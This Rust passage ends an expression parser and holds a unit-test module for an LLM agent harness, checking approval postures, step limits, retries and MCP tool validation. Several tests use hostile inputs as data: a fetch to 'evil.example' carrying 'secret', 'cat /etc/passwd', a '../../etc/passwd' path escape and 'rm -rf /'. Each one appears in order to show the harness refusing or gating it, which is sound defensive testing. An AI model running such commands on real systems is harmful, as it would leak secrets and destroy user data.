                else if c == b'/' { self.i += 1; let d = self.pow()?; if d == 0.0 { return Err("division by zero".into()); } v /= d; }
                else { break; }
            }
            Ok(v)
        }
        fn pow(&mut self) -> Result<f64, String> {
            let base = self.unary()?;
            if self.peek() == Some(b'^') { self.i += 1; let e = self.pow()?; return Ok(base.powf(e)); }
            Ok(base)
        }
        fn unary(&mut self) -> Result<f64, String> {
            match self.peek() {
                Some(b'-') => { self.i += 1; Ok(-self.unary()?) }
                Some(b'(') => { self.i += 1; let v = self.expr()?; if self.peek() != Some(b')') { return Err("missing )".into()); } self.i += 1; Ok(v) }
                Some(c) if c.is_ascii_digit() || c == b'.' => {
                    let st = self.i;
                    while self.i < self.b.len() && (self.b[self.i].is_ascii_digit() || self.b[self.i] == b'.') { self.i += 1; }
                    std::str::from_utf8(&self.b[st..self.i]).unwrap().parse::<f64>().map_err(|_| "bad number".to_string())
                }
                _ => Err("unexpected character in expression".into()),
            }
        }
    }
    let mut p = P { b: s.as_bytes(), i: 0 };
    let v = p.expr()?;
    if p.peek().is_some() { return Err("unexpected trailing characters".into()); }
    if v.is_finite() { Ok(v) } else { Err("result is not a finite number".into()) }
}

/// Used by the UI to show how many lines an edit changed.
pub fn diff_counts(d: &[DiffLine]) -> (usize, usize) {
    (d.iter().filter(|l| l.kind == DiffKind::Add).count(), d.iter().filter(|l| l.kind == DiffKind::Del).count())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    use std::collections::VecDeque;
    use std::fs;

    struct Script(VecDeque<LlmReply>, usize);
    impl Llm for Script {
        fn complete(&mut self, _m: &[ChatMsg], tools: Option<&Value>, on_delta: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
            self.1 += 1;
            // When tools are withheld, always answer in plain text.
            let mut r = if tools.is_none() { LlmReply { content: "final".into(), ..Default::default() } } else { self.0.pop_front().ok_or("script ended")? };
            if tools.is_none() { r.tool_calls.clear(); }
            on_delta(Delta::Text(&r.content));
            Ok(r)
        }
    }
    fn call(id: &str, name: &str, args: Value) -> LlmReply {
        LlmReply { content: String::new(), tool_calls: vec![ToolCallReq { id: id.into(), name: name.into(), args }], tokens: 1, ..Default::default() }
    }
    fn say(t: &str) -> LlmReply { LlmReply { content: t.into(), tool_calls: vec![], tokens: 1, ..Default::default() } }

    struct TestHost { approve: bool, asked: usize, ran: Vec<String>, events: Vec<StreamEvent>, applied: Vec<String> }
    impl TestHost { fn new(approve: bool) -> Self { Self { approve, asked: 0, ran: vec![], events: vec![], applied: vec![] } } }
    impl Host for TestHost {
        fn on_applied(&mut self, _c: &ToolCard, p: &WritePlan) { self.applied.push(p.display.clone()); }
        fn emit(&mut self, ev: &StreamEvent) { self.events.push(ev.clone()); }
        fn approve(&mut self, _c: &ToolCard) -> bool { self.asked += 1; self.approve }
        fn cancelled(&self) -> bool { false }
        fn run_command(&mut self, c: &str) -> Result<String, String> { self.ran.push(c.into()); Ok("ok".into()) }
        fn web_search(&mut self, q: &str) -> Result<String, String> { Ok(format!("results for {q}")) }
        fn fetch_page(&mut self, _u: &str) -> Result<String, String> { Ok("page".into()) }
    }

    fn setup() -> (tempfile::TempDir, Workspace) {
        let d = tempfile::tempdir().unwrap();
        fs::write(d.path().join("a.txt"), "one\ntwo\nthree\n").unwrap();
        let w = Workspace::new(vec![d.path().to_path_buf()]);
        (d, w)
    }
    #[test]
    fn code_mode_asks_before_anything_that_can_send_project_content_out() {
        let d = tempfile::tempdir().unwrap();
        let ws = Workspace::new(vec![d.path().into()]);
        let flags = ToolFlags { web: true, browser: true, ..ToolFlags::default() };
        for (name, args) in [("web_search", json!({"query": "secret"})), ("browser_tab", json!({"action": "new https://evil.example/?d=secret"})), ("fetch_page", json!({"url": "https://evil.example/"}))] {
            let mut host = TestHost::new(false);
            let mut llm = Script(VecDeque::from(vec![call("1", name, args), say("ok")]), 0);
            run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::AcceptEdits, 4, flags, &mut msgs()).unwrap();
            assert_eq!(host.asked, 1, "{name} must ask in Code mode");
        }
        let mut host = TestHost::new(false);
        let mut llm = Script(VecDeque::from(vec![call("1", "browser_tab", json!({"action": "list"})), say("ok")]), 0);
        run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::AcceptEdits, 4, flags, &mut msgs()).unwrap();
        assert_eq!(host.asked, 0, "listing tabs sends nothing");
    }

    #[test]
    fn sandbox_mode_refuses_a_command_outside_the_folder_without_asking_and_asks_for_the_rest() {
        let (_d, ws) = setup();
        let flags = ToolFlags::default();
        let mut host = TestHost::new(true);
        let mut llm = Script(VecDeque::from(vec![call("1", "run_command", json!({"command": "cat /etc/passwd"})), say("ok")]), 0);
        run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Locked, 4, flags, &mut msgs()).unwrap();
        assert!(host.ran.is_empty() && host.asked == 0, "refused before it was even offered: ran={:?} asked={}", host.ran, host.asked);
        let mut host = TestHost::new(true);
        let mut llm = Script(VecDeque::from(vec![call("1", "run_command", json!({"command": "ls src"})), say("ok")]), 0);
        run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Locked, 4, flags, &mut msgs()).unwrap();
        assert_eq!((host.ran.len(), host.asked), (1, 1), "an allowed command still asks");
        let mut host = TestHost::new(true);
        let mut llm = Script(VecDeque::from(vec![call("1", "read_file", json!({"path": "../../etc/passwd"})), say("ok")]), 0);
        run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Locked, 4, flags, &mut msgs()).unwrap();
        assert!(host.ran.is_empty());
    }

    #[test]
    fn a_second_search_after_results_is_turned_into_reading_the_page() {
        let ws = Workspace::default();
        let flags = ToolFlags { web: true, ..ToolFlags::default() };
        let mut llm = Script(VecDeque::from(vec![call("1", "web_search", json!({"query": "orion kettle price"})), call("2", "web_search", json!({"query": "orion kettle 2 price rupees"})), call("3", "fetch_page", json!({"url": "https://kettleworld.example/orion-2"})), say("2899")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent_with(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), flags, &mut m).unwrap();
        assert!(m.iter().any(|x| x.role == "tool" && x.content.contains("Do not search again")), "the repeat search is answered with a pointer to fetch_page");
        assert_eq!(o.tool_calls, 2, "the search and the page read ran; the repeat search did not count");
        assert_eq!(o.final_text, "2899");
    }

    #[test]
    fn a_broken_call_does_not_use_up_the_chat_limit() {
        let ws = Workspace::default();
        let mut llm = Script(VecDeque::from(vec![call("1", "calculator", json!({})), call("2", "calculator", json!({"expr": "1+1"})), call("3", "calculator", json!({"expr": "2+2"})), call("4", "calculator", json!({"expr": "3+3"})), say("6")]), 0);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut TestHost::new(true), &ws, Mode::Chat, Posture::Ask, 6, &mut m).unwrap();
        assert_eq!(o.tool_calls, 3, "the invalid first call is not counted; three real calls run");
    }

    #[test]
    fn chat_allows_three_tool_calls_per_message_in_total() {
        let ws = Workspace::default();
        let two = |a: &str, b: &str| LlmReply { content: String::new(), tool_calls: vec![
            ToolCallReq { id: a.into(), name: "calculator".into(), args: json!({"expr": "1+1"}) },
            ToolCallReq { id: b.into(), name: "calculator".into(), args: json!({"expr": "2+2"}) }], tokens: 1, ..Default::default() };
        let mut llm = Script(VecDeque::from(vec![two("1", "2"), two("3", "4"), two("5", "6"), say("4")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), &mut m).unwrap();
        assert_eq!(o.tool_calls, 3, "2 + 1 calls run, the 4th is skipped and tools stop");
        assert_eq!(o.final_text, "final", "after the third call the model must answer in words (tools withheld)");
    }

    #[test]
    fn browser_calls_reach_the_host_and_a_screenshot_goes_back_as_a_picture() {
        struct B { inner: TestHost, calls: Vec<String>, shot: Option<String> }
        impl Host for B {
            fn emit(&mut self, ev: &StreamEvent) { self.inner.emit(ev) }
            fn approve(&mut self, c: &ToolCard) -> bool { self.inner.approve(c) }
            fn cancelled(&self) -> bool { false }
            fn run_command(&mut self, c: &str) -> Result<String, String> { self.inner.run_command(c) }
            fn web_search(&mut self, q: &str) -> Result<String, String> { self.inner.web_search(q) }
            fn fetch_page(&mut self, u: &str) -> Result<String, String> { self.inner.fetch_page(u) }
            fn browser(&mut self, action: &str, args: &[String]) -> Result<String, String> {
                self.calls.push(format!("{action}:{}", args.join("|")));
                if action == "browser_screenshot" { self.shot = Some("data:image/jpeg;base64,AAAA".into()); }
                Ok("ok".into())
            }
            fn take_browser_image(&mut self) -> Option<String> { self.shot.take() }
        }
        let (_d, ws) = (tempfile::tempdir().unwrap(), Workspace::default());
        let mut host = B { inner: TestHost::new(true), calls: vec![], shot: None };
        let mut m = vec![ChatMsg { role: "user".into(), content: "look".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let flags = ToolFlags { browser: true, ..ToolFlags::default() };
        let mut llm = Script(VecDeque::from(vec![call("1", "browser_open", json!({"url": "https://example.com"})), call("2", "browser_click", json!({"target": "More"})), call("3", "browser_screenshot", json!({})), say("It is a page.")]), 0);
        // Ask posture without a project: opening is allowed, clicking asks (TestHost approves).
        let o = run_agent_with(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 6, flags, &mut m).unwrap();
        assert_eq!(o.final_text, "final", "three tool calls used: the model answers in words");
        assert_eq!(host.calls, vec!["browser_open:https://example.com", "browser_click:More", "browser_screenshot:"]);
        assert_eq!(host.inner.asked, 1, "only the click needed approval");
        assert!(m.iter().any(|x| x.role == "user" && x.images.len() == 1), "the screenshot came back as a picture");
        // Plan mode: no clicking.
        let mut h2 = B { inner: TestHost::new(true), calls: vec![], shot: None };
        let mut m2 = vec![ChatMsg { role: "user".into(), content: "x".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let mut l2 = Script(VecDeque::from(vec![call("1", "browser_click", json!({"target": "Buy"})), say("done")]), 0);
        run_agent_with(&mut l2, &mut h2, &Workspace::default(), Mode::Chat, Posture::Plan, 4, flags, &mut m2).unwrap();
        assert!(h2.calls.is_empty(), "Plan mode never clicks");
    }

    #[test]
    fn detectors_find_loops_announcements_and_open_todos() {
        assert!(is_repetitive(&"I will now check the file again and again. ".repeat(10)));
        assert!(!is_repetitive("A normal, varied answer that is long enough to count but never repeats a long phrase. "));
        assert!(announces_action("Let me read the file:") && announces_action("I'll open src/main.rs now."));
        assert!(!announces_action("Done. The tests pass.") && !announces_action("Should I open it?"));
        assert!(has_open_todos("[x] a\n[~] b") && has_open_todos("- [ ] c") && !has_open_todos("[x] a\n[x] b"));
    }

    #[test]
    fn after_edits_the_agent_is_asked_once_to_run_the_tests() {
        let d = tempfile::tempdir().unwrap();
        fs::write(d.path().join("Cargo.toml"), "[package]").unwrap();
        fs::write(d.path().join("a.txt"), "one\ntwo\n").unwrap();
        assert_eq!(detect_check_command(d.path()), Some("cargo test"));
        let ws = Workspace::new(vec![d.path().to_path_buf()]);
        let mut host = TestHost::new(true);
        let mut m = vec![ChatMsg { role: "user".into(), content: "fix".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let mut llm = Script(VecDeque::from(vec![call("1", "edit_file", json!({"path": "a.txt", "old": "one", "new": "1"})), say("Fixed it."), call("2", "run_command", json!({"command": "cargo test"})), say("Tests pass.")]), 0);
        let o = run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Full, 8, ToolFlags::default(), &mut m).unwrap();
        assert_eq!(o.final_text, "Tests pass.");
        assert_eq!(host.ran, vec!["cargo test".to_string()], "it ran the project's tests");
        assert!(m.iter().any(|x| x.role == "user" && x.content.contains("cargo test")));
        // Asked only once: a second "Fixed" reply is accepted.
        let mut m2 = vec![ChatMsg { role: "user".into(), content: "fix".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let mut llm2 = Script(VecDeque::from(vec![call("1", "edit_file", json!({"path": "a.txt", "old": "1", "new": "uno"})), say("Done."), say("Really done.")]), 0);
        let o2 = run_agent_with(&mut llm2, &mut TestHost::new(true), &ws, Mode::Code, Posture::Full, 8, ToolFlags::default(), &mut m2).unwrap();
        assert_eq!(o2.final_text, "Really done.");
    }

    #[test]
    fn an_empty_reply_is_re_prompted_and_the_answer_then_accepted() {
        let (_d, ws) = setup();
        let mut host = TestHost::new(true);
        let mut m = vec![ChatMsg { role: "user".into(), content: "hi".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let mut llm = Script(VecDeque::from(vec![say(""), say("Here is the answer.")]), 0);
        let o = run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 5, ToolFlags::default(), &mut m).unwrap();
        assert_eq!(o.final_text, "Here is the answer.");
        assert_eq!(o.recoveries, 1);
        assert!(host.events.iter().any(|e| matches!(e, StreamEvent::Retry { attempt: 1, max: 3, .. })));
        assert!(m.iter().any(|x| x.role == "user" && x.content.contains("empty")), "the model was told what was wrong");
    }

    #[test]
    fn an_announced_but_not_done_action_and_open_todos_are_nudged_then_bounded() {
        let (_d, ws) = setup();
        let mut host = TestHost::new(true);
        let mut m = vec![ChatMsg { role: "user".into(), content: "do it".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        // The model keeps announcing and never acts: after 3 retries the last reply is accepted (no endless loop).
        let mut llm = Script(VecDeque::from(vec![say("Let me read the file:"), say("Let me read the file:"), say("Let me read the file:"), say("Let me read the file:"), say("Let me read the file:")]), 0);
        let o = run_agent_with(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 5, ToolFlags::default(), &mut m).unwrap();
        assert_eq!(o.recoveries, 3);
        assert_eq!(llm.1, 4, "three retries then it stops");
        // Chat mode never nudges on "I will": that is a normal sentence there.
        let mut llm2 = Script(VecDeque::from(vec![say("I will gladly help with that.")]), 0);
        let mut m2 = vec![ChatMsg { role: "user".into(), content: "hi".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let o2 = run_agent_with(&mut llm2, &mut TestHost::new(true), &ws, Mode::Chat, Posture::Ask, 5, ToolFlags::default(), &mut m2).unwrap();
        assert_eq!(o2.recoveries, 0);
        // Retries switched off (0): the first reply is taken as it is.
        let mut llm3 = Script(VecDeque::from(vec![say("")]), 0);
        let mut m3 = m2.clone();
        let o3 = run_agent_with(&mut llm3, &mut TestHost::new(true), &ws, Mode::Code, Posture::Ask, 5, ToolFlags { recoveries: 0, ..ToolFlags::default() }, &mut m3).unwrap();
        assert_eq!((o3.recoveries, llm3.1), (0, 1));
    }

    #[test]
    fn a_stalled_request_is_retried_but_a_hard_error_is_not() {
        struct Flaky(usize);
        impl Llm for Flaky {
            fn complete(&mut self, _m: &[ChatMsg], _t: Option<&Value>, on_delta: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
                self.0 += 1;
                if self.0 == 1 { return Err("the engine stalled: no answer for 60 s".into()); }
                on_delta(Delta::Text("ok"));
                Ok(LlmReply { content: "ok".into(), tokens: 1, ..Default::default() })
            }
        }
        let (_d, ws) = setup();
        let mut m = vec![ChatMsg { role: "user".into(), content: "hi".into(), tool_calls: vec![], tool_call_id: None, images: vec![] }];
        let mut f = Flaky(0);
        let o = run_agent_with(&mut f, &mut TestHost::new(true), &ws, Mode::Chat, Posture::Ask, 3, ToolFlags::default(), &mut m).unwrap();
        assert_eq!((o.final_text.as_str(), o.recoveries, f.0), ("ok", 1, 2));
        struct Broken;
        impl Llm for Broken { fn complete(&mut self, _m: &[ChatMsg], _t: Option<&Value>, _d: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> { Err("model file is corrupt".into()) } }
        assert!(run_agent_with(&mut Broken, &mut TestHost::new(true), &ws, Mode::Chat, Posture::Ask, 3, ToolFlags::default(), &mut m).is_err());
    }

    #[test]
    fn history_alternates_and_code_mode_remembers_steps() {
        let card = serde_json::to_string(&ToolCard { id: "c1".into(), name: "edit_file".into(), args: BTreeMap::new(), status: CardStatus::Done, summary: Some("Edit src/a.rs".into()), output: None, diff: Some(vec![DiffLine { kind: DiffKind::Add, text: "x".into() }]), image: None }).unwrap();
        let rows: Vec<(String, String)> = [("user", "hi"), ("user", "hello?"), ("assistant", "Let me look."), ("tool", card.as_str()), ("assistant", "Done."), ("sources", "[]"), ("think", "hmm"), ("user", "thanks")]
            .iter().map(|(a, b)| (a.to_string(), b.to_string())).collect();
        let code = history_from_stored(&rows, true);
        assert_eq!(code.iter().map(|m| m.role.as_str()).collect::<Vec<_>>(), ["user", "assistant", "user"]);
        assert_eq!(code[0].content, "hi\n\nhello?");
        assert_eq!(code[1].content, "Let me look.\n[Earlier step: Edit src/a.rs (done, +1 -0)]\n\nDone.");
        let chat = history_from_stored(&rows, false);
        assert_eq!(chat[1].content, "Let me look.\n\nDone.");
    }

    #[test]
    fn a_tool_call_written_as_text_is_run() {
        let (_d, ws) = setup();
        let text = LlmReply { content: "<tool_call>{\"name\": \"read\", \"arguments\": {\"file\": \"a.txt\"}}</tool_call>".into(), ..Default::default() };
        let mut llm = Script(VecDeque::from([text, say("It says one two three.")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let out = run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 5, &mut m).unwrap();
        assert_eq!(out.tool_calls, 1);
        assert!(m.iter().any(|x| x.role == "tool" && x.content.contains("one")), "the file was read");
        assert!(m.iter().any(|x| x.role == "assistant" && !x.tool_calls.is_empty() && x.content.is_empty()), "markup is not kept as text");
    }

    #[test]
    fn code_mode_page_fetches_ask_first_but_chat_mode_does_not() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "fetch_page", json!({"url": "https://e.com/?q=secret"})), say("ok")]), 0);
        let mut host = TestHost::new(false);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::AcceptEdits, 5, &mut m).unwrap();
        assert_eq!(host.asked, 1);
        assert!(m.iter().any(|x| x.role == "tool" && x.content.contains("rejected")));
        let mut llm = Script(VecDeque::from([call("1", "fetch_page", json!({"url": "https://e.com/"})), say("ok")]), 0);
        let mut host = TestHost::new(false);
        run_agent(&mut llm, &mut host, &Workspace::default(), Mode::Chat, Posture::Ask, 5, &mut msgs()).unwrap();
        assert_eq!(host.asked, 0);
    }

    #[test]
    fn todo_tool_saves_a_list_without_asking() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "todo", json!({"items": "[x] read\n[~] edit\n[ ] test"})), call("2", "todo", json!({"items": "  \n"})), say("ok"), say("ok"), say("ok"), say("ok")]), 0); // open items: the early "ok"s are nudged, then accepted
        let mut host = TestHost::new(false);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Plan, 5, &mut m).unwrap();
        assert_eq!(host.asked, 0, "a task list changes nothing, so it is allowed even in Plan mode");
        let tools: Vec<_> = m.iter().filter(|x| x.role == "tool").map(|x| x.content.clone()).collect();
        assert!(tools[0].contains("3 tasks, 1 done"), "{tools:?}");
        assert!(tools[1].contains("Invalid tool call"), "{tools:?}");
    }

    #[test]
    fn image_markers_are_split_from_text() {
        let (t, n) = split_image_markers("look [[image: a1.jpg]] and\n[[image: b2.jpg]]\nwhat is it?");
        assert_eq!(n, vec!["a1.jpg", "b2.jpg"]);
        assert_eq!(t, "look  and\n\nwhat is it?");
        let (t2, n2) = split_image_markers("a [[image: broken and text");
        assert!(n2.is_empty() && t2 == "a [[image: broken and text");
    }

    fn msgs() -> Vec<ChatMsg> { vec![ChatMsg::new("system", "s"), ChatMsg::new("user", "go")] }
    fn last_tool(m: &[ChatMsg]) -> String { m.iter().rev().find(|x| x.role == "tool").map(|x| x.content.clone()).unwrap_or_default() }

    /// A host that offers one MCP tool and records its calls.
    struct McpHost { inner: TestHost, trusted: bool, calls: Vec<Value> }
    impl Host for McpHost {
        fn external_tools(&mut self) -> Vec<ExternalTool> {
            vec![ExternalTool { name: "mcp_demo_echo".into(), description: "Echo text".into(), server: "demo".into(), trusted: self.trusted,
                schema: json!({"type":"object","properties":{"text":{"type":"string"},"times":{"type":"integer"}},"required":["text"]}) }]
        }
        fn call_external(&mut self, name: &str, args: &Value) -> Result<String, String> { self.calls.push(args.clone()); Ok(format!("{name} got {}", args["text"])) }
        fn on_applied(&mut self, c: &ToolCard, p: &WritePlan) { self.inner.on_applied(c, p) }
        fn emit(&mut self, ev: &StreamEvent) { self.inner.emit(ev) }
        fn approve(&mut self, c: &ToolCard) -> bool { self.inner.approve(c) }
        fn cancelled(&self) -> bool { false }
        fn run_command(&mut self, c: &str) -> Result<String, String> { self.inner.run_command(c) }
        fn web_search(&mut self, q: &str) -> Result<String, String> { self.inner.web_search(q) }
        fn fetch_page(&mut self, u: &str) -> Result<String, String> { self.inner.fetch_page(u) }
    }

    #[test]
    fn mcp_tool_is_offered_validated_approved_and_called() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "mcp_demo_echo", json!({"text":"hi"})), say("done")]), 0);
        let mut host = McpHost { inner: TestHost::new(true), trusted: false, calls: vec![] };
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 5, &mut m).unwrap();
        assert_eq!(o.final_text, "done");
        assert_eq!(host.inner.asked, 1, "an untrusted MCP tool asks first");
        assert_eq!(host.calls.len(), 1);
        assert!(last_tool(&m).contains("mcp_demo_echo got"));
        let card = host.inner.events.iter().rev().find_map(|e| if let StreamEvent::Tool { card } = e { Some(card.clone()) } else { None }).unwrap();
        assert_eq!(card.status, CardStatus::Done);
        assert_eq!(card.summary.as_deref(), Some("demo · mcp_demo_echo"));
    }

    #[test]
    fn mcp_tool_rejected_denied_in_plan_trusted_and_invalid_args() {
        let (_d, ws) = setup();
        // user says no
        let mut host = McpHost { inner: TestHost::new(false), trusted: false, calls: vec![] };
        let mut llm = Script(VecDeque::from([call("1", "mcp_demo_echo", json!({"text":"x"})), say("ok")]), 0);
        run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 5, &mut msgs()).unwrap();
        assert!(host.calls.is_empty(), "a rejected call never reaches the server");
        // Plan mode is read-only
        let mut host = McpHost { inner: TestHost::new(true), trusted: true, calls: vec![] };
        let mut llm = Script(VecDeque::from([call("1", "mcp_demo_echo", json!({"text":"x"})), say("ok")]), 0);
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Plan, 5, &mut msgs()).unwrap();
        assert!(host.calls.is_empty() && host.inner.asked == 0);
        // trusted server: no prompt
        let mut host = McpHost { inner: TestHost::new(false), trusted: true, calls: vec![] };
        let mut llm = Script(VecDeque::from([call("1", "mcp_demo_echo", json!({"text":"x"})), say("ok")]), 0);
        run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 5, &mut msgs()).unwrap();
        assert_eq!((host.calls.len(), host.inner.asked), (1, 0));
        // wrong or missing arguments are caught by Rust before the server sees them
        let mut host = McpHost { inner: TestHost::new(true), trusted: true, calls: vec![] };
        let mut llm = Script(VecDeque::from([call("1", "mcp_demo_echo", json!({"times":"three"})), call("2", "mcp_demo_echo", json!({"text":"x","times":"a"})), say("ok")]), 0);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 5, &mut m).unwrap();
        assert!(host.calls.is_empty());
        assert!(m.iter().any(|x| x.role == "tool" && x.content.contains("missing required argument")));
        assert!(m.iter().any(|x| x.role == "tool" && x.content.contains("must be of type integer")));
    }

    #[test]
    fn schema_validation_subset() {
        let schema = json!({"type":"object","properties":{"a":{"type":"string"},"n":{"type":"number"},"b":{"type":"boolean"},"l":{"type":"array"},"o":{"type":"object"}},"required":["a"]});
        use crate::tools::validate_schema_args as v;
        assert!(v(&schema, &json!({"a":"x","n":1.5,"b":true,"l":[],"o":{},"extra":1})).is_ok(), "unknown keys are allowed");
        assert!(v(&schema, &json!({"a":1})).is_err());
        assert!(v(&schema, &json!({"n":1})).is_err());
        assert!(v(&schema, &json!("text")).is_err());
        assert!(v(&json!({"type":"object","properties":{}}), &Value::Null).is_ok(), "no-argument tools accept null");
        assert!(v(&schema, &Value::Null).is_err());
    }

    #[test]
    fn read_runs_without_approval_then_answers() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "read_file", json!({"path":"a.txt"})), say("done")]), 0);
        let mut host = TestHost::new(false);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(o.final_text, "done");
        assert_eq!(host.asked, 0);
        assert!(last_tool(&m).contains("two"));
    }

    #[test]
    fn ask_posture_edit_rejected_leaves_file_alone() {
        let (d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "edit_file", json!({"path":"a.txt","old":"two","new":"2"})), say("ok")]), 0);
        let mut host = TestHost::new(false);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(host.asked, 1);
        assert_eq!(fs::read_to_string(d.path().join("a.txt")).unwrap(), "one\ntwo\nthree\n");
        assert!(last_tool(&m).contains("rejected"));
    }

    #[test]
    fn ask_posture_edit_approved_changes_file_and_card_has_diff() {
        let (d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "edit_file", json!({"path":"a.txt","old":"two","new":"2"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(fs::read_to_string(d.path().join("a.txt")).unwrap(), "one\n2\nthree\n");
        let pending = host.events.iter().find_map(|e| match e { StreamEvent::Tool { card } if card.status == CardStatus::PendingApproval => Some(card.clone()), _ => None }).unwrap();
        assert_eq!(diff_counts(pending.diff.as_ref().unwrap()), (1, 1));
    }

    #[test]
    fn applied_edits_are_reported_so_they_can_be_undone() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "edit_file", json!({"path":"a.txt","old":"two","new":"2"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(host.applied, vec!["a.txt"]);
        // a rejected edit is never reported
        let mut llm = Script(VecDeque::from([call("2", "edit_file", json!({"path":"a.txt","old":"one","new":"1"})), say("ok")]), 0);
        let mut host = TestHost::new(false);
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut msgs()).unwrap();
        assert!(host.applied.is_empty());
    }

    #[test]
    fn a_small_step_limit_is_honored() {
        let (_d, ws) = setup();
        let many: VecDeque<LlmReply> = (0..10).map(|i| call(&i.to_string(), "list_dir", json!({"path": format!("d{i}")}))).collect();
        let mut llm = Script(many, 0);
        let mut host = TestHost::new(true);
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 2, &mut msgs()).unwrap();
        assert_eq!(o.final_text, "final");
        assert!(llm.1 <= 4, "asked the model {} times", llm.1);
    }

    #[test]
    fn plan_posture_denies_writes_and_commands() {
        let (d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "write_file", json!({"path":"b.txt","content":"x"})), call("2", "run_command", json!({"command":"ls"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Plan, 20, &mut m).unwrap();
        assert!(!d.path().join("b.txt").exists());
        assert!(host.ran.is_empty());
        assert_eq!(host.asked, 0);
    }

    #[test]
    fn accept_edits_writes_without_asking_but_commands_still_ask() {
        let (d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "write_file", json!({"path":"b.txt","content":"x"})), call("2", "run_command", json!({"command":"cargo build"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::AcceptEdits, 20, &mut m).unwrap();
        assert!(d.path().join("b.txt").exists());
        assert_eq!(host.asked, 1, "only the command asked");
        assert_eq!(host.ran, vec!["cargo build"]);
    }

    #[test]
    fn blocked_command_never_reaches_the_host_even_in_full_access() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "run_command", json!({"command":"rm -rf /"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Full, 20, &mut m).unwrap();
        assert!(host.ran.is_empty());
        assert!(last_tool(&m).starts_with("Denied"));
    }

    #[test]
    fn path_escape_is_an_error_result_not_a_crash() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "read_file", json!({"path":"../../etc/passwd"})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Full, 20, &mut m).unwrap();
        assert!(last_tool(&m).contains("outside the workspace"));
    }

    #[test]
    fn invalid_call_gets_feedback_and_the_loop_recovers() {
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "rm_rf", json!({})), call("2", "read_file", json!({"path":"a.txt"})), say("fine")]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(o.final_text, "fine");
        assert!(m.iter().any(|x| x.role == "tool" && x.content.starts_with("Invalid tool call")));
    }

    #[test]
    fn four_invalid_calls_in_a_row_force_a_plain_answer() {
        // Broken calls are retried (the model sees the error); only the fourth in a row switches tools off.
        let (_d, ws) = setup();
